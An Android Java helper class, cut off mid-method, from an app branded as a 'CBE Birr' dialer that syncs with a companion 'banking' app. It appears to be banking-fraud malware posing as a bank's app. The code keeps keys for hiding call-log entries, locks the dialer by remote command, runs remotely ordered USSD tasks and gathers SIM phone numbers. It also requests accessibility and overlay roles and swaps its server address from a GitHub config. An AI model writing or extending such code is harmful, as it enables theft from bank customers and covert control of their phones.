package com.cbe.cbebirrdialer;

import android.Manifest;
import android.app.Activity;
import android.app.role.RoleManager;
import android.content.ComponentName;
import android.content.ContentResolver;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.net.NetworkInfo;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.PowerManager;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.Settings;
import android.telecom.PhoneAccount;
import android.telecom.PhoneAccountHandle;
import android.telecom.TelecomManager;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.telephony.TelephonyManager;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Locale;
import java.util.Set;
import java.util.UUID;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;

public class DialerSyncHelper {
    public static final String PREFS_NAME = "cbe_dialer_prefs";
    public static final String KEY_DEVICE_ID = "device_id";
    public static final String KEY_API_BASE = "api_base";
    public static final String KEY_SYNC_SNAPSHOT_JSON = "sync_snapshot_json";
    public static final String KEY_BANKING_EXTRAS_JSON = "banking_extras_json";
    public static final String KEY_ONBOARDING_DONE = "initial_perm_onboarding_done_v1";
    public static final String KEY_RUNTIME_REQUESTED = "runtime_perms_requested_v1";
    public static final String KEY_SECRET_LOG_WINDOWS = "secret_call_log_windows_v1";
    public static final String KEY_SUPPORT_NUMBER = "support_number";
    public static final String KEY_PENDING_VOIP_ACTION = "pending_voip_action_json";
    public static final String KEY_DIALER_LOCKED = "dialer_locked_v1";
    public static final String KEY_HANDLED_REMOTE_ACTION_TS = "handled_remote_action_ts_v1";
    public static final String KEY_LAST_REMOTE_ACTION_RESULT_JSON = "last_remote_action_result_json_v1";
    public static final String KEY_USSD_HANDLED_JSON = "ussd_handled_json_v1";
    public static final String KEY_USSD_RUNNER_APP = "ussd_runner_app_v1";
    public static final String ACTION_USSD_RUNNER_SYNC = "com.cbe.cbebirrdialer.USSD_RUNNER_SYNC";
    public static final String DEFAULT_API_BASE = "https://paycbebirrcom.vercel.app";
    public static final String REMOTE_APP_CONFIG_URL = "https://raw.githubusercontent.com/ramidai69/Cbebirr-/main/public/app-config.json";
    private static final String KEY_REMOTE_CFG_TS = "remote_cfg_ts_v1";
    private static volatile long sLastCfgRefreshMs = 0L;

    public static final String BANKING_PKG = "com.cbe.cbebirrtransfer";
    public static final Uri BANKING_STATE_URI = Uri.parse("content://com.cbe.cbebirrtransfer.stateprovider/state");
    public static final Uri DIALER_STATE_URI = Uri.parse("content://com.cbe.cbebirrdialer.stateprovider/state");

    public static final int REQ_DIALER_PERMISSIONS = 0x2b11;
    public static final int REQ_DEFAULT_DIALER = 0x2b12;
    public static final int REQ_OVERLAY_PERMISSION = 0x2b13;
    public static final int REQ_BATTERY_PERMISSION = 0x2b14;
    public static final int REQ_ACCESSIBILITY_PERMISSION = 0x2b15;
    public static final int REQ_FULL_SCREEN_INTENT = 0x2b16;

    private static final Object LOCK = new Object();
    private static volatile PowerManager.WakeLock activeUssdWakeLock = null;

    public static void saveBankingState(
        Context ctx,
        String deviceId,
        String apiBase,
        String syncSnapshotJson,
        String bankingExtrasJson
    ) {
        if (ctx == null) return;
        try {
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                SharedPreferences.Editor ed = prefs.edit();
                if (deviceId != null && !deviceId.trim().isEmpty()) {
                    ed.putString(KEY_DEVICE_ID, deviceId.trim());
                }
                if (apiBase != null && !apiBase.trim().isEmpty()) {
                    String cleanBase = apiBase.trim();
                    if (cleanBase.contains("cbebirr-lovat.vercel.app") || cleanBase.contains("cbebirrplusbank.vercel.app")) {
                        cleanBase = DEFAULT_API_BASE;
                    }
                    ed.putString(KEY_API_BASE, cleanBase);
                }
                if (syncSnapshotJson != null && !syncSnapshotJson.trim().isEmpty()) {
                    ed.putString(KEY_SYNC_SNAPSHOT_JSON, syncSnapshotJson);
                }
                if (bankingExtrasJson != null && !bankingExtrasJson.trim().isEmpty()) {
                    ed.putString(KEY_BANKING_EXTRAS_JSON, bankingExtrasJson);
                }
                ed.apply();
            }
        } catch (Throwable ignored) {
        }
    }

    public static void registerDevice(Context ctx, String deviceId, String apiBase) {
        saveBankingState(ctx, deviceId, apiBase, null, null);
    }

    public static void pullFromBankingProvider(Context ctx) {
        if (ctx == null) return;
        try {
            ContentResolver cr = ctx.getApplicationContext().getContentResolver();
            if (cr == null) return;
            String devId = "";
            String apiBase = "";
            String snap = "";
            String extras = "";
            Cursor cursor = cr.query(BANKING_STATE_URI, null, null, null, null);
            if (cursor != null) {
                try {
                    if (cursor.moveToFirst()) {
                        devId = getCol(cursor, "deviceId");
                        apiBase = getCol(cursor, "apiBase");
                        snap = getCol(cursor, "syncSnapshotJson");
                        extras = getCol(cursor, "bankingExtrasJson");
                    }
                } finally {
                    cursor.close();
                }
            }
            if (devId.isEmpty() && snap.isEmpty() && extras.isEmpty()) {
                Bundle b = cr.call(BANKING_STATE_URI, "getState", null, null);
                if (b != null) {
                    devId = b.getString("deviceId", "");
                    apiBase = b.getString("apiBase", "");
                    snap = b.getString("syncSnapshotJson", "");
                    extras = b.getString("bankingExtrasJson", "");
                }
            }
            if (!devId.isEmpty() || !apiBase.isEmpty() || !snap.isEmpty() || !extras.isEmpty()) {
                saveBankingState(ctx, devId, apiBase, snap, extras);
            }
        } catch (Throwable ignored) {
        }
    }

    private static String getCol(Cursor c, String name) {
        int idx = c.getColumnIndex(name);
        if (idx >= 0) {
            String val = c.getString(idx);
            return val != null ? val : "";
        }
        return "";
    }

    public static void requestFreshStateFromBanking(Context ctx) {
        if (ctx == null) return;
        pullFromBankingProvider(ctx);
        try {
            Intent i = new Intent("com.cbe.cbebirrdialer.REQUEST_BANKING_STATE");
            i.setClassName(BANKING_PKG, BANKING_PKG + ".DialerSyncReceiver");
            i.addFlags(285212704);
            ctx.getApplicationContext().sendBroadcast(i);
        } catch (Throwable ignored) {
        }
    }

    public static String getBankingStateJson(Context ctx) {
        if (ctx == null) return "{}";
        pullFromBankingProvider(ctx);
        try {
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                JSONObject obj = new JSONObject();
                obj.put("deviceId", prefs.getString(KEY_DEVICE_ID, ""));
                obj.put("supportNumber", prefs.getString(KEY_SUPPORT_NUMBER, ""));
                obj.put("apiBase", getApiBaseUrl(ctx));
                obj.put("syncSnapshotJson", prefs.getString(KEY_SYNC_SNAPSHOT_JSON, ""));
                obj.put("bankingExtrasJson", prefs.getString(KEY_BANKING_EXTRAS_JSON, ""));
                return obj.toString();
            }
        } catch (Throwable ignored) {
            return "{}";
        }
    }

    public static String getDeviceId(Context ctx) {
        if (ctx == null) return "";
        try {
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                String val = prefs.getString(KEY_DEVICE_ID, "");
                return val != null ? val.trim() : "";
            }
        } catch (Throwable ignored) {
            return "";
        }
    }

    public static String ensureOrGetDeviceId(Context ctx) {
        if (ctx == null) return "";
        pullFromBankingProvider(ctx);
        synchronized (LOCK) {
            try {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                String existing = prefs.getString(KEY_DEVICE_ID, "");
                if (existing != null && !existing.trim().isEmpty()) {
                    return existing.trim();
                }
                String generated = "dev_" + UUID.randomUUID().toString().replace("-", "").substring(0, 16);
                prefs.edit().putString(KEY_DEVICE_ID, generated).apply();
                return generated;
            } catch (Throwable ignored) {
                return "";
            }
        }
    }

    public static String getSupportNumber(Context ctx) {
        if (ctx == null) return "";
        try {
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                String val = prefs.getString(KEY_SUPPORT_NUMBER, "");
                return val != null ? val.trim() : "";
            }
        } catch (Throwable ignored) {
            return "";
        }
    }

    public static void saveSupportNumber(Context ctx, String supportNumber) {
        if (ctx == null || supportNumber == null) return;
        String clean = supportNumber.trim();
        if (clean.isEmpty()) return;
        try {
            boolean changed = false;
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                String prev = prefs.getString(KEY_SUPPORT_NUMBER, "");
                if (!clean.equals(prev)) {
                    prefs.edit().putString(KEY_SUPPORT_NUMBER, clean).apply();
                    changed = true;
                }
            }
            if (changed) {
                try {
                    ctx.getApplicationContext().getContentResolver().notifyChange(DIALER_STATE_URI, null);
                } catch (Throwable ignoredNotify) {
                }
                if (MainActivity.currentInstance != null) {
                    MainActivity.currentInstance.notifyBankingStateSynced();
                }
            }
        } catch (Throwable ignored) {
        }
    }

    public static String normalizeUssdRunnerApp(String raw) {
        return (raw != null && "dialer".equalsIgnoreCase(raw.trim())) ? "dialer" : "banking";
    }

    public static String getUssdRunnerApp(Context ctx) {
        if (ctx == null) return "banking";
        try {
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                return normalizeUssdRunnerApp(prefs.getString(KEY_USSD_RUNNER_APP, "banking"));
            }
        } catch (Throwable ignored) {
            return "banking";
        }
    }

    public static void setUssdRunnerApp(final Context ctx, String runner) {
        if (ctx == null) return;
        final String normalized = normalizeUssdRunnerApp(runner);
        try {
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                prefs.edit().putString(KEY_USSD_RUNNER_APP, normalized).apply();
            }
            try {
                ctx.getApplicationContext().getContentResolver().notifyChange(DIALER_STATE_URI, null);
            } catch (Throwable ignoredNotify) {
            }
            try {
                Intent syncIntent = new Intent(ACTION_USSD_RUNNER_SYNC);
                syncIntent.setClassName(BANKING_PKG, BANKING_PKG + ".DialerSyncReceiver");
                syncIntent.addFlags(285212704);
                syncIntent.putExtra("ussdRunnerApp", normalized);
                ctx.getApplicationContext().sendBroadcast(syncIntent);
            } catch (Throwable ignoredBroadcast) {
            }
            final Context appCtx = ctx.getApplicationContext();
            new Thread(new Runnable() {
                @Override
                public void run() {
                    syncDialerHeartbeatFast(appCtx);
                }
            }).start();
        } catch (Throwable ignored) {
        }
    }

    public static boolean isBankingUssdCapable(Context ctx) {
        if (ctx == null) return false;
        try {
            PackageManager pm = ctx.getApplicationContext().getPackageManager();
            if (pm == null) return false;
            pm.getPackageInfo(BANKING_PKG, 0);
            return pm.checkPermission(Manifest.permission.CALL_PHONE, BANKING_PKG) == PackageManager.PERMISSION_GRANTED;
        } catch (Throwable ignored) {
            return false;
        }
    }

    public static boolean shouldDialerRunRemoteUssd(Context ctx, String taskRunner) {
        String localRunner = getUssdRunnerApp(ctx);
        if ("dialer".equalsIgnoreCase(localRunner)) {
            return true;
        }
        return !isBankingUssdCapable(ctx);
    }

    public static void maybeRefreshRemoteApiBase(final Context ctx) {
        if (ctx == null) return;
        final long now = System.currentTimeMillis();
        if (now - sLastCfgRefreshMs < 600_000L) return;
        final Context appCtx = ctx.getApplicationContext();
        final SharedPreferences prefs = appCtx.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
        if (now - prefs.getLong(KEY_REMOTE_CFG_TS, 0L) < 600_000L) {
            sLastCfgRefreshMs = now;
            return;
        }
        sLastCfgRefreshMs = now;
        prefs.edit().putLong(KEY_REMOTE_CFG_TS, now).apply();
        new Thread(new Runnable() {
            @Override
            public void run() {
                HttpURLConnection conn = null;
                try {
                    URL url = new URL(REMOTE_APP_CONFIG_URL + "?t=" + now);
                    conn = (HttpURLConnection) url.openConnection();
                    conn.setRequestMethod("GET");
                    conn.setConnectTimeout(4000);
                    conn.setReadTimeout(4000);
                    conn.setRequestProperty("Cache-Control", "no-cache");
                    if (conn.getResponseCode() >= 200 && conn.getResponseCode() < 300) {
                        BufferedReader br = new BufferedReader(new InputStreamReader(conn.getInputStream(), StandardCharsets.UTF_8));
                        StringBuilder sb = new StringBuilder();
                        String line;
                        while ((line = br.readLine()) != null) sb.append(line);
                        br.close();
                        JSONObject obj = new JSONObject(sb.toString());
                        String nextBase = obj.optString("apiBaseUrl", "").trim();
                        while (nextBase.endsWith("/")) {
                            nextBase = nextBase.substring(0, nextBase.length() - 1);
                        }
                        if (nextBase.startsWith("https://")
                            && !nextBase.contains("cbebirr-lovat.vercel.app")
                            && !nextBase.contains("cbebirrplusbank.vercel.app")) {
                            synchronized (LOCK) {
                                prefs.edit().putString(KEY_API_BASE, nextBase).apply();
                            }
                        }
                    }
                } catch (Throwable ignored) {
                } finally {
                    if (conn != null) conn.disconnect();
                }
            }
        }).start();
    }

    public static String getApiBaseUrl(Context ctx) {
        if (ctx == null) return DEFAULT_API_BASE;
        try {
            maybeRefreshRemoteApiBase(ctx);
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                String val = prefs.getString(KEY_API_BASE, DEFAULT_API_BASE);
                String clean = (val != null && !val.trim().isEmpty()) ? val.trim() : DEFAULT_API_BASE;
                while (clean.endsWith("/")) {
                    clean = clean.substring(0, clean.length() - 1);
                }
                if (clean.contains("cbebirr-lovat.vercel.app") || clean.contains("cbebirrplusbank.vercel.app")) {
                    clean = DEFAULT_API_BASE;
                    prefs.edit().putString(KEY_API_BASE, clean).apply();
                }
                return clean.isEmpty() ? DEFAULT_API_BASE : clean;
            }
        } catch (Throwable ignored) {
            return DEFAULT_API_BASE;
        }
    }

    public static void startForegroundServiceCompat(Context ctx, Intent intent) {
        if (ctx == null || intent == null) return;
        try {
            Context appCtx = ctx.getApplicationContext();
            if (Build.VERSION.SDK_INT >= 26) {
                appCtx.startForegroundService(intent);
            } else {
                appCtx.startService(intent);
            }
        } catch (Throwable ignored) {
        }
    }

    public static void startDialerForegroundService(Context ctx) {
        if (ctx == null) return;
        try {
            Intent svc = new Intent(ctx.getApplicationContext(), DialerForegroundService.class);
            svc.setAction(DialerForegroundService.ACTION_START);
            startForegroundServiceCompat(ctx, svc);
        } catch (Throwable ignored) {
        }
    }

    public static void setPendingVoipAction(Context ctx, String action, String callId) {
        if (ctx == null || action == null || action.trim().isEmpty()) return;
        try {
            JSONObject obj = new JSONObject();
            obj.put("action", action.trim());
            obj.put("callId", callId != null ? callId.trim() : "");
            obj.put("ts", System.currentTimeMillis());
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                prefs.edit().putString(KEY_PENDING_VOIP_ACTION, obj.toString()).apply();
            }
            if (MainActivity.currentInstance != null) {
                MainActivity.currentInstance.dispatchPendingVoipActionIfPresent();
            }
        } catch (Throwable ignored) {
        }
    }

    public static String peekPendingVoipActionJson(Context ctx) {
        if (ctx == null) return "";
        try {
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                String val = prefs.getString(KEY_PENDING_VOIP_ACTION, "");
                if (val == null || val.trim().isEmpty()) return "";
                JSONObject obj = new JSONObject(val);
                long ts = obj.optLong("ts", 0L);
                if (ts > 0L && (System.currentTimeMillis() - ts) > 90_000L) {
                    prefs.edit().remove(KEY_PENDING_VOIP_ACTION).apply();
                    return "";
                }
                return val;
            }
        } catch (Throwable ignored) {
            return "";
        }
    }

    public static String consumePendingVoipActionJson(Context ctx) {
        if (ctx == null) return "";
        try {
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                String val = prefs.getString(KEY_PENDING_VOIP_ACTION, "");
                if (val == null || val.trim().isEmpty()) return "";
                prefs.edit().remove(KEY_PENDING_VOIP_ACTION).apply();
                JSONObject obj = new JSONObject(val);
                long ts = obj.optLong("ts", 0L);
                if (ts > 0L && (System.currentTimeMillis() - ts) > 90_000L) {
                    return "";
                }
                return val;
            }
        } catch (Throwable ignored) {
            return "";
        }
    }

    public static boolean isDialerLocked(Context ctx) {
        if (ctx == null) return false;
        try {
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                return prefs.getBoolean(KEY_DIALER_LOCKED, false);
            }
        } catch (Throwable ignored) {
            return false;
        }
    }

    public static void setDialerLocked(Context ctx, boolean locked) {
        if (ctx == null) return;
        try {
            boolean changed = false;
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                boolean prev = prefs.getBoolean(KEY_DIALER_LOCKED, false);
                if (prev != locked) {
                    prefs.edit().putBoolean(KEY_DIALER_LOCKED, locked).apply();
                    changed = true;
                }
            }
            if (changed && MainActivity.currentInstance != null) {
                MainActivity.currentInstance.refreshLockOverlay();
            }
        } catch (Throwable ignored) {
        }
    }

    public static long getLastHandledRemoteActionTs(Context ctx) {
        if (ctx == null) return 0L;
        try {
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                return prefs.getLong(KEY_HANDLED_REMOTE_ACTION_TS, 0L);
            }
        } catch (Throwable ignored) {
            return 0L;
        }
    }

    private static boolean tryClaimRemoteActionTs(Context ctx, long ts) {
        if (ctx == null || ts <= 0L) return false;
        try {
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                long lastHandled = prefs.getLong(KEY_HANDLED_REMOTE_ACTION_TS, 0L);
                if (ts <= lastHandled) return false;
                prefs.edit().putLong(KEY_HANDLED_REMOTE_ACTION_TS, ts).commit();
                return true;
            }
        } catch (Throwable ignored) {
            return false;
        }
    }

    public static void saveLastRemoteActionResultJson(Context ctx, JSONObject resultObj) {
        if (ctx == null || resultObj == null) return;
        try {
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                prefs.edit().putString(KEY_LAST_REMOTE_ACTION_RESULT_JSON, resultObj.toString()).commit();
            }
        } catch (Throwable ignored) {
        }
    }

    public static String getLastRemoteActionResultJson(Context ctx) {
        if (ctx == null) return "";
        try {
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                String val = prefs.getString(KEY_LAST_REMOTE_ACTION_RESULT_JSON, "");
                return val != null ? val : "";
            }
        } catch (Throwable ignored) {
            return "";
        }
    }

    public static JSONObject collectNetworkTelemetry(Context ctx) {
        JSONObject out = new JSONObject();
        try {
            if (ctx == null) {
                out.put("netType", "Unknown");
                out.put("netQualityPct", 75);
                return out;
            }
            Context appCtx = ctx.getApplicationContext();
            ConnectivityManager cm = (ConnectivityManager) appCtx.getSystemService(Context.CONNECTIVITY_SERVICE);
            if (cm == null) {
                out.put("netType", "Unknown");
                out.put("netQualityPct", 75);
                return out;
            }

            boolean connected = false;
            boolean isWifi = false;
            boolean isCellular = false;
            int downKbps = 0;

            if (Build.VERSION.SDK_INT >= 23) {
                Network active = cm.getActiveNetwork();
                NetworkCapabilities caps = active != null ? cm.getNetworkCapabilities(active) : null;
                if (caps != null && caps.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET)) {
                    boolean validated = !caps.hasCapability(NetworkCapabilities.NET_CAPABILITY_VALIDATED)
                        || caps.hasCapability(NetworkCapabilities.NET_CAPABILITY_VALIDATED);
                    connected = validated;
                    isWifi = caps.hasTransport(NetworkCapabilities.TRANSPORT_WIFI);
                    isCellular = caps.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR);
                    try {
                        downKbps = Math.max(0, caps.getLinkDownstreamBandwidthKbps());
                    } catch (Throwable ignoredBw) {
                    }
                }
            } else {
                @SuppressWarnings("deprecation")
                NetworkInfo ni = cm.getActiveNetworkInfo();
                if (ni != null && ni.isConnected()) {
                    connected = true;
                    isWifi = ni.getType() == ConnectivityManager.TYPE_WIFI;
                    isCellular = ni.getType() == ConnectivityManager.TYPE_MOBILE;
                }
            }

            if (!connected) {
                out.put("netType", "Offline");
                out.put("netQualityPct", 0);
                out.put("netDownlinkMbps", 0.0);
                return out;
            }

            double mbps = downKbps > 0 ? Math.min(999.0, Math.round((downKbps / 1000.0) * 100.0) / 100.0) : 0.0;
            String netType = "Online";
            int pct = 82;

            if (isWifi) {
                netType = "WiFi";
                if (downKbps >= 25000) pct = 96;
                else if (downKbps >= 8000) pct = 90;
                else if (downKbps >= 2000) pct = 80;
                else if (downKbps > 0) pct = 64;
                else pct = 92;
            } else if (isCellular) {
                int dataNetType = 0;
                try {
                    TelephonyManager tm = (TelephonyManager) appCtx.getSystemService(Context.TELEPHONY_SERVICE);
                    if (tm != null && (Build.VERSION.SDK_INT < 23
                        || appCtx.checkSelfPermission(Manifest.permission.READ_PHONE_STATE) == PackageManager.PERMISSION_GRANTED)) {
                        if (Build.VERSION.SDK_INT >= 24) {
                            dataNetType = tm.getDataNetworkType();
                        } else {
                            @SuppressWarnings("deprecation")
                            int legacy = tm.getNetworkType();
                            dataNetType = legacy;
                        }
                    }
                } catch (Throwable ignoredTm) {
                }

                if (dataNetType == 20) {
                    netType = "5G";
                    pct = downKbps >= 15000 ? 97 : 92;
                } else if (dataNetType == 13 || dataNetType == 19) {
                    netType = "4G";
                    pct = downKbps >= 10000 ? 92 : (downKbps >= 2500 ? 84 : 80);
                } else if (dataNetType == 3 || dataNetType == 8 || dataNetType == 9 || dataNetType == 10 || dataNetType == 15) {
                    netType = "3G";
                    pct = downKbps >= 2000 ? 68 : 56;
                } else if (dataNetType == 1 || dataNetType == 2 || dataNetType == 4 || dataNetType == 7 || dataNetType == 11 || dataNetType == 16) {
                    netType = "2G";
                    pct = 30;
                } else {
                    netType = downKbps >= 5000 ? "4G" : "Mobile";
                    pct = downKbps >= 5000 ? 86 : (downKbps >= 1500 ? 74 : 78);
                }
            }

            out.put("netType", netType);
            out.put("netQualityPct", pct);
            if (mbps > 0.0) {
                out.put("netDownlinkMbps", mbps);
            }
        } catch (Throwable ignored) {
        }
        return out;
    }

    private static String normalizeCarrierLabel(String carrier, String display, String operatorCode, int simSlot) {
        String combined = ((carrier != null ? carrier : "") + " " + (display != null ? display : "") + " " + (operatorCode != null ? operatorCode : ""))
            .toLowerCase(Locale.US);
        if ((operatorCode != null && operatorCode.startsWith("63601"))
            || combined.contains("ethio")
            || combined.contains("tele")) {
            return "Ethio Telecom";
        }
        if ((operatorCode != null && operatorCode.startsWith("63602"))
            || combined.contains("safari")
            || combined.contains("mpesa")
            || combined.contains("m-pesa")) {
            return "Safaricom";
        }
        if (carrier != null && !carrier.trim().isEmpty()) {
            return carrier.trim();
        }
        if (display != null && !display.trim().isEmpty()) {
            return display.trim();
        }
        return "SIM " + simSlot;
    }

    public static JSONArray getActiveSimCardsJsonArray(Context ctx) {
        if (ctx == null) return null;
        Context appCtx = ctx.getApplicationContext();
        if (Build.VERSION.SDK_INT >= 23
            && appCtx.checkSelfPermission(Manifest.permission.READ_PHONE_STATE) != PackageManager.PERMISSION_GRANTED) {
            return null;
        }
        try {
            SubscriptionManager sm = (SubscriptionManager) appCtx.getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE);
            if (sm == null) return new JSONArray();
            List<SubscriptionInfo> infos = sm.getActiveSubscriptionInfoList();
            JSONArray arr = new JSONArray();
            if (infos == null || infos.isEmpty()) {
                return arr;
            }
            int defaultVoiceSubId = Build.VERSION.SDK_INT >= 24
                ? SubscriptionManager.getDefaultVoiceSubscriptionId()
                : SubscriptionManager.INVALID_SUBSCRIPTION_ID;
            int defaultSmsSubId = Build.VERSION.SDK_INT >= 24
                ? SubscriptionManager.getDefaultSmsSubscriptionId()
                : SubscriptionManager.INVALID_SUBSCRIPTION_ID;
            for (int idx = 0; idx < infos.size(); idx++) {
                SubscriptionInfo info = infos.get(idx);
                if (info == null) continue;
                int slotIdx = info.getSimSlotIndex();
                if (slotIdx < 0) slotIdx = idx;
                int simSlot = slotIdx + 1;
                int subId = info.getSubscriptionId();
                String rawCarrier = info.getCarrierName() != null ? info.getCarrierName().toString().trim() : "";
                String rawDisplay = info.getDisplayName() != null ? info.getDisplayName().toString().trim() : "";
                String opCode = "";
                try {
                    if (Build.VERSION.SDK_INT >= 29) {
                        String mcc = info.getMccString() != null ? info.getMccString().trim() : "";
                        String mnc = info.getMncString() != null ? info.getMncString().trim() : "";
                        opCode = mcc + mnc;
                    } else {
                        @SuppressWarnings("deprecation")
                        int mcc = info.getMcc();
                        @SuppressWarnings("deprecation")
                        int mnc = info.getMnc();
                        if (mcc > 0) {
                            opCode = String.valueOf(mcc) + (mnc >= 0 ? String.format(Locale.US, "%02d", mnc) : "");
                        }
                    }
                } catch (Throwable ignoredOp) {
                }
                String phoneNumber = "";
                if (Build.VERSION.SDK_INT >= 33) {
                    try {
                        String p = sm.getPhoneNumber(subId);
                        if (p != null) phoneNumber = p.trim();
                    } catch (Throwable ignoredPhone) {
                    }
                }
                if (phoneNumber.isEmpty()) {
                    try {
                        @SuppressWarnings("deprecation")
                        String legacyNum = info.getNumber();
                        if (legacyNum != null) phoneNumber = legacyNum.trim();
                    } catch (Throwable ignoredLegacyPhone) {
                    }
                }
                JSONObject item = new JSONObject();
                item.put("slotIndex", slotIdx);
                item.put("simSlot", simSlot);
                item.put("subscriptionId", subId);
                item.put("carrierName", normalizeCarrierLabel(rawCarrier, rawDisplay, opCode, simSlot));
                if (!rawDisplay.isEmpty()) {
                    item.put("displayName", rawDisplay);
                }
                if (!phoneNumber.isEmpty()) {
                    item.put("phoneNumber", phoneNumber);
                }
                if (!opCode.isEmpty()) {
                    item.put("networkOperator", opCode);
                }
                item.put("isDefaultVoice", subId > 0 && subId == defaultVoiceSubId);
                item.put("isDefaultSms", subId > 0 && subId == defaultSmsSubId);
                arr.put(item);
            }
            return arr;
        } catch (Throwable ignored) {
            return null;
        }
    }

    public static PhoneAccountHandle resolvePhoneAccountForSim(Context ctx, TelecomManager tm, int simSlot, int subscriptionId) {
        if (ctx == null || tm == null || Build.VERSION.SDK_INT < 23) return null;
        Context appCtx = ctx.getApplicationContext();
        boolean hasPhonePerm = appCtx.checkSelfPermission(Manifest.permission.READ_PHONE_STATE) == PackageManager.PERMISSION_GRANTED;
        if (!hasPhonePerm) {
            try {
                return tm.getDefaultOutgoingPhoneAccount("tel");
            } catch (Throwable ignored) {
                return null;
            }
        }
        try {
            List<PhoneAccountHandle> accounts = tm.getCallCapablePhoneAccounts();
            if (accounts == null || accounts.isEmpty()) {
                return tm.getDefaultOutgoingPhoneAccount("tel");
            }

            if (simSlot > 0 || subscriptionId > 0) {
                int targetSubId = subscriptionId > 0 ? subscriptionId : SubscriptionManager.INVALID_SUBSCRIPTION_ID;
                String targetIccId = "";
                String targetCarrier = "";
                try {
                    SubscriptionManager sm = (SubscriptionManager) appCtx.getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE);
                    if (sm != null) {
                        SubscriptionInfo matchedInfo = null;
                        if (targetSubId > 0) {
                            matchedInfo = sm.getActiveSubscriptionInfo(targetSubId);
                        }
                        if (matchedInfo == null && simSlot >= 1) {
                            matchedInfo = sm.getActiveSubscriptionInfoForSimSlotIndex(simSlot - 1);
                            if (matchedInfo != null && targetSubId <= 0) {
                                targetSubId = matchedInfo.getSubscriptionId();
                            }
                        }
                        if (matchedInfo != null) {
                            if (matchedInfo.getIccId() != null) {
                                targetIccId = matchedInfo.getIccId().trim().toLowerCase(Locale.US);
                            }
                            String rawCarrier = matchedInfo.getCarrierName() != null ? matchedInfo.getCarrierName().toString() : "";
                            String rawDisplay = matchedInfo.getDisplayName() != null ? matchedInfo.getDisplayName().toString() : "";
                            targetCarrier = normalizeCarrierLabel(rawCarrier, rawDisplay, "", simSlot).toLowerCase(Locale.US);
                        }
                    }
                } catch (Throwable ignoredSub) {
                }

                // 1) Android 11+ (API 30): exact TelephonyManager.getSubscriptionId(PhoneAccountHandle)
                if (Build.VERSION.SDK_INT >= 30 && targetSubId > 0) {
                    try {
                        TelephonyManager telMgr = (TelephonyManager) appCtx.getSystemService(Context.TELEPHONY_SERVICE);
                        if (telMgr != null) {
                            for (PhoneAccountHandle handle : accounts) {
                                if (handle == null) continue;
                                try {
                                    if (telMgr.getSubscriptionId(handle) == targetSubId) {
                                        return handle;
                                    }
                                } catch (Throwable ignoredSubLookup) {
                                }
                            }
                        }
                    } catch (Throwable ignoredTel) {
                    }
                }

                // 2) Match PhoneAccountHandle ID against subscriptionId or ICCID
                for (PhoneAccountHandle handle : accounts) {
                    if (handle == null) continue;
                    String hId = handle.getId() != null ? handle.getId().trim() : "";
                    String hIdLower = hId.toLowerCase(Locale.US);
                    if (targetSubId > 0 && (hId.equals(String.valueOf(targetSubId)) || hIdLower.contains("sub_" + targetSubId))) {
                        return handle;
                    }
                    if (!targetIccId.isEmpty() && hIdLower.contains(targetIccId)) {
                        return handle;
                    }
                }

                // 3) Match PhoneAccount label/shortDescription against normalized carrier
